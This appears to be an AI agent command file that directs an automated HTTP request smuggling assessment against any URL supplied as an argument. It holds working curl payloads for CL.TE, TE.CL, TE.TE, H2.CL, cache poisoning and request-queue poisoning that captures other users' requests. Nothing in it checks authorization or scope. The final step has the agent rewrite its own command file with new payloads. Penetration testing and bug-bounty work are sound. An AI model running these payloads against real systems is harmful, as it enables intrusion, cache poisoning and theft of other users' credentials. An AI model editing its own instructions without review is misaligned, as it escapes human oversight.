# HTTP Request Smuggling

Target: $ARGUMENTS

Execute a full HTTP Request Smuggling assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "http-smuggling"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

HTTP Request Smuggling exploits disagreement between a front-end proxy (nginx, CDN, gateway) and back-end server on how to parse Transfer-Encoding and Content-Length headers.

Identify the stack:
```bash
# Fingerprint front-end proxy
curl -s -I {TARGET_URL} | grep -iE "server:|via:|x-powered-by:|x-cache:|cf-ray:|x-amzn"

# Check if HTTP/1.1 is supported (required for smuggling)
curl -s --http1.1 -I {TARGET_URL} -w "HTTP version: %{http_version}\n"

# Check if HTTP/2 is supported (H2.CL and H2.TE variants)
curl -s --http2 -I {TARGET_URL} -w "HTTP version: %{http_version}\n"
```

---

## Phase 3 — Attack

### Attack 1 — CL.TE (Front-end uses Content-Length, back-end uses Transfer-Encoding)

Send a request where Content-Length covers the entire body but Transfer-Encoding: chunked causes the back-end to stop reading early, leaving a prefix poisoning the next request.

```bash
# CL.TE timing probe — if vulnerable, second request will hang ~10s
curl -s -X POST {TARGET_URL} \
  --http1.1 \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nX' \
  --max-time 15 \
  -w "\nTime: %{time_total}s\nHTTP: %{http_code}\n"
```

### Attack 2 — TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length)

```bash
# TE.CL smuggling probe
curl -s -X POST {TARGET_URL} \
  --http1.1 \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Length: 3" \
  -d $'8\r\nSMUGGLED\r\n0\r\n\r\n' \
  --max-time 15 \
  -w "\nTime: %{time_total}s\nHTTP: %{http_code}\n"
```

### Attack 3 — TE.TE (Obfuscated Transfer-Encoding)

Front-end and back-end both support TE but one ignores obfuscated variants:

```bash
# Test obfuscated TE headers that one server may reject:
for te_val in "chunked" "chunked, chunked" "Chunked" "CHUNKED" "xchunked" "chunked\t" " chunked"; do
  echo -n "TE [$te_val]: "
  curl -s -X POST {TARGET_URL} \
    --http1.1 \
    -H "Transfer-Encoding: $te_val" \
    -H "Content-Length: 6" \
    -d $'0\r\n\r\nX' \
    --max-time 10 \
    -w "%{http_code}\n" -o /dev/null
done
```

### Attack 4 — H2.CL (HTTP/2 downgrade smuggling)

When front-end is HTTP/2 but proxies to HTTP/1.1 back-end:

```bash
# Inject Content-Length in HTTP/2 request header
curl -s -X POST {TARGET_URL} \
  --http2 \
  -H "content-length: 0" \
  -H "transfer-encoding: chunked" \
  -d $'0\r\n\r\n' \
  --max-time 10 \
  -w "\nHTTP: %{http_code}\n"
```

### Attack 5 — Differential Response (Confirm Smuggling)

If timing probe suggests CL.TE, try to poison a response for the next request:

```bash
# Step 1: Send smuggled request that prepends "GPOST" to next request
curl -s -X POST {TARGET_URL} \
  --http1.1 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 44" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nGPOST / HTTP/1.1\r\nContent-Length: 15\r\n\r\nsmuggled=hello' \
  --max-time 10

# Step 2: Send normal request — if smuggled, it appends to the poisoned prefix
curl -s -X POST {TARGET_URL} \
  --http1.1 \
  -H "Content-Length: 5" \
  -d "hello" \
  --max-time 10 \
  -w "\nHTTP: %{http_code}\n"
# Vulnerable: returns 405 (GPOST not allowed) or unusual response
```

### Attack 6 — Cache Poisoning via Smuggling

```bash
# Try to poison the cache of a victim resource by smuggling a response
curl -s -X POST {TARGET_URL}/static/app.js \
  --http1.1 \
  -H "Content-Length: 50" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nGET /static/app.js HTTP/1.1\r\nFoo: bar' \
  --max-time 10 \
  -w "\nHTTP: %{http_code}\n"
```

### Attack 7 — Request Queue Poisoning (Steal Other Users' Requests)

```bash
# Poison back-end to capture next user's request body into a response
curl -s -X POST {TARGET_URL}/api/search \
  --http1.1 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 130" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nPOST /api/search HTTP/1.1\r\nHost: {TARGET_DOMAIN}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 200\r\n\r\nq=' \
  --max-time 10
```

---

## Phase 4 — Confirm

Confirmed if ANY of:
- Timing probe causes ~10s delay (back-end waiting for more data)
- Second normal request returns unexpected response (405, 400 with "GPOST")
- Differential response shows back-end is consuming a different body than sent
- Cache response contains injected content

Timing alone is NOT confirmation — server may be slow. Require at least two consistent timing hits OR a differential response.

---

## Phase 5 — Report

No confirmed findings: print "No confirmed HTTP Request Smuggling on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# HTTP Request Smuggling — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** Critical | CVSS v3: {score} ({vector})

## Summary
{Variant (CL.TE / TE.CL / H2.CL), which proxy/back-end pair, what is achievable}

## Vulnerable Endpoint
{URL + method}

## Smuggling Variant
{CL.TE / TE.CL / TE.TE / H2.CL}

## Proof of Concept

### Step 1 — Timing Probe
```bash
{exact curl command}
```

### Step 2 — Differential Response Confirmation
```bash
{request 1}
{request 2 — shows unexpected response}
```

### Raw HTTP Requests
```
{full request 1 with all headers}

---

{full request 2}
```

### Response Evidence
```
{unexpected response confirming smuggling}
```

## Impact
{Concrete — bypass access controls, steal credentials from other users' requests, cache poisoning, request queue hijacking}

## Severity Rationale
- H1 Scale: Critical
- CVSS v3: {vector} — Score: {score}

## Remediation
- Normalize Transfer-Encoding and Content-Length handling at the front-end proxy
- Disable HTTP/1.1 keep-alive if not required
- Ensure front-end and back-end use the same HTTP parsing library
- Enable HTTP/2 end-to-end (eliminates CL/TE ambiguity)
- Deploy WAF rules that reject requests with both CL and TE headers
```

---

## Phase 6 — Self-Update

Append new confirmed smuggling variants or payloads to C:\Users\Harikrishna_Valugond\.claude\commands\http-smuggling.md.
